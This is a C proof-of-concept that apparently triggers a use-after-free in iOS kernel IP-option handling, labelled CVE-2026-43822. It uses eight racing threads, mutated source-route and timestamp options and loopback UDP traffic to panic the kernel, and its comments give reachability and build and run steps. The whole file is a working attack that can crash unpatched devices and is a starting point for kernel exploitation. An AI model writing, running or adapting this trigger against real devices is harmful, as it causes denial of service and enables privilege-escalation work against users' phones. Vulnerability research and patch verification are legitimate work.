// ipopt_uaf_fuzz.c - CVE-2026-43822 candidate trigger
// iOS 18.7.8 A12: ip_input IP-option path had attacker-influenced lookup arg
// ([pkt+0xc]) + missing lock -> UAF. Fixed in 18.7.10.
// Reachability: setsockopt(IP_OPTIONS) + sendto(127.0.0.1) - loopback packets
// traverse ip_input options processing. No special entitlement needed.
//
// Build for iOS: clang -O2 -o ipopt_fuzz ipopt_uaf_fuzz.c
// Run on device; watch for panic. Multiple threads race option processing.

#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <stdint.h>
#include <unistd.h>
#include <errno.h>
#include <pthread.h>
#include <sys/socket.h>
#include <sys/types.h>
#include <netinet/in.h>
#include <arpa/inet.h>
#include <netinet/ip.h>

#define NTHREADS 8
#define ITERS    200000

static volatile int stop;

// option payloads: {type,len,...} IP options are TLV: copy/class/num byte,
// length byte, data. EOL=0, NOP=1.
static const uint8_t optsets[][64] = {
    // loose source route (131) with varying ptr/addr lists
    {0x83,0x44,0x04, 127,0,0,1, 127,0,0,1, 127,0,0,1, 127,0,0,1,
     127,0,0,1, 127,0,0,1, 127,0,0,1, 127,0,0,1, 0},
    // strict source route (137)
    {0x89,0x44,0x04, 127,0,0,1, 127,0,0,1, 127,0,0,1, 127,0,0,1,
     127,0,0,1, 127,0,0,1, 127,0,0,1, 127,0,0,1, 0},
    // record route (7)
    {0x07,0x44,0x04, 0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,
     0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0, 0},
    // timestamp (68)
    {0x44,0x44,0x05, 0x0f, 0,0,0,0, 0,0,0,0, 0,0,0,0, 0,0,0,0,
     0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0, 0},
    // security (130)
    {0x82,0x2c,0x01,0x00,0x00,0x01, 0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0, 0},
    // stream id (136)
    {0x88,0x04,0x12,0x34, 0},
    // commercial security (134)
    {0x86,0x10,0x01,0x02,0x03,0x04,0x05,0x06,0x07,0x08,0x09,0x0a,0x0b,0x0c,0x0d,0x0e,0x0f,0x10, 0},
    // extended security (130, class 2)
    {0xc2,0x20,0x01,0x01,0x00,0x00,0x01,0x02,0x03,0x04,0x05,0x06,0x07,0x08,0x09,0x0a,
     0x0b,0x0c,0x0d,0x0e,0x0f,0x10,0x11,0x12,0x13,0x14,0x15,0x16,0x17,0x18,0x19,0x1a, 0},
};
#define NOPTSETS (sizeof(optsets)/sizeof(optsets[0]))

// malformed/truncated variants: valid header, short/long declared len
static uint8_t fuzzbuf[40];

static void *worker(void *arg)
{
    long tid = (long)arg;
    int s = socket(AF_INET, SOCK_DGRAM, 0);
    if (s < 0) { perror("socket"); return NULL; }
    int one = 1;
    setsockopt(s, SOL_SOCKET, SO_REUSEADDR, &one, sizeof(one));

    struct sockaddr_in dst;
    memset(&dst, 0, sizeof(dst));
    dst.sin_family = AF_INET;
    dst.sin_port = htons(9 + (tid % 100));
    dst.sin_addr.s_addr = htonl(INADDR_LOOPBACK);

    char payload[64];
    memset(payload, 0x41, sizeof(payload));

    for (int it = 0; it < ITERS && !stop; it++) {
        int which = (it + tid) % NOPTSETS;
        // rotate which option set; occasionally fuzz lengths/ptr bytes
        uint8_t opt[64];
        memcpy(opt, optsets[which], sizeof(opt));
        if ((it & 0x3f) == 0) {
            // mutate pointer byte (offset of first addr in LSRR/SSRR)
            opt[2] = (uint8_t)(4 + (it % 40));
        }
        if ((it & 0x7f) == 0) {
            // random tail garbage
            for (int k = 8; k < 40; k++) opt[k] = (uint8_t)(it * 31 + k);
        }
        socklen_t ol = (socklen_t)(8 + (it % 32));
        setsockopt(s, IPPROTO_IP, IP_OPTIONS, opt, ol);

        // also try IPOPT-style on raw? keep UDP for ip_input path
        sendto(s, payload, sizeof(payload), 0,
               (struct sockaddr *)&dst, sizeof(dst));

        // drain occasionally so rcv queue doesn't stall
        if ((it & 0xff) == 0) {
            char rb[256];
            recv(s, rb, sizeof(rb), MSG_DONTWAIT);
        }
    }
    close(s);
    return NULL;
}

int main(void)
{
    setvbuf(stdout, NULL, _IONBF, 0);
    printf("[*] ipopt UAF fuzz start: %d threads x %d iters\n", NTHREADS, ITERS);
    pthread_t th[NTHREADS];
    for (long i = 0; i < NTHREADS; i++)
        pthread_create(&th[i], NULL, worker, (void *)i);
    for (int i = 0; i < NTHREADS; i++)
        pthread_join(th[i], NULL);
    printf("[*] done - kernel alive\n");
    return 0;
}
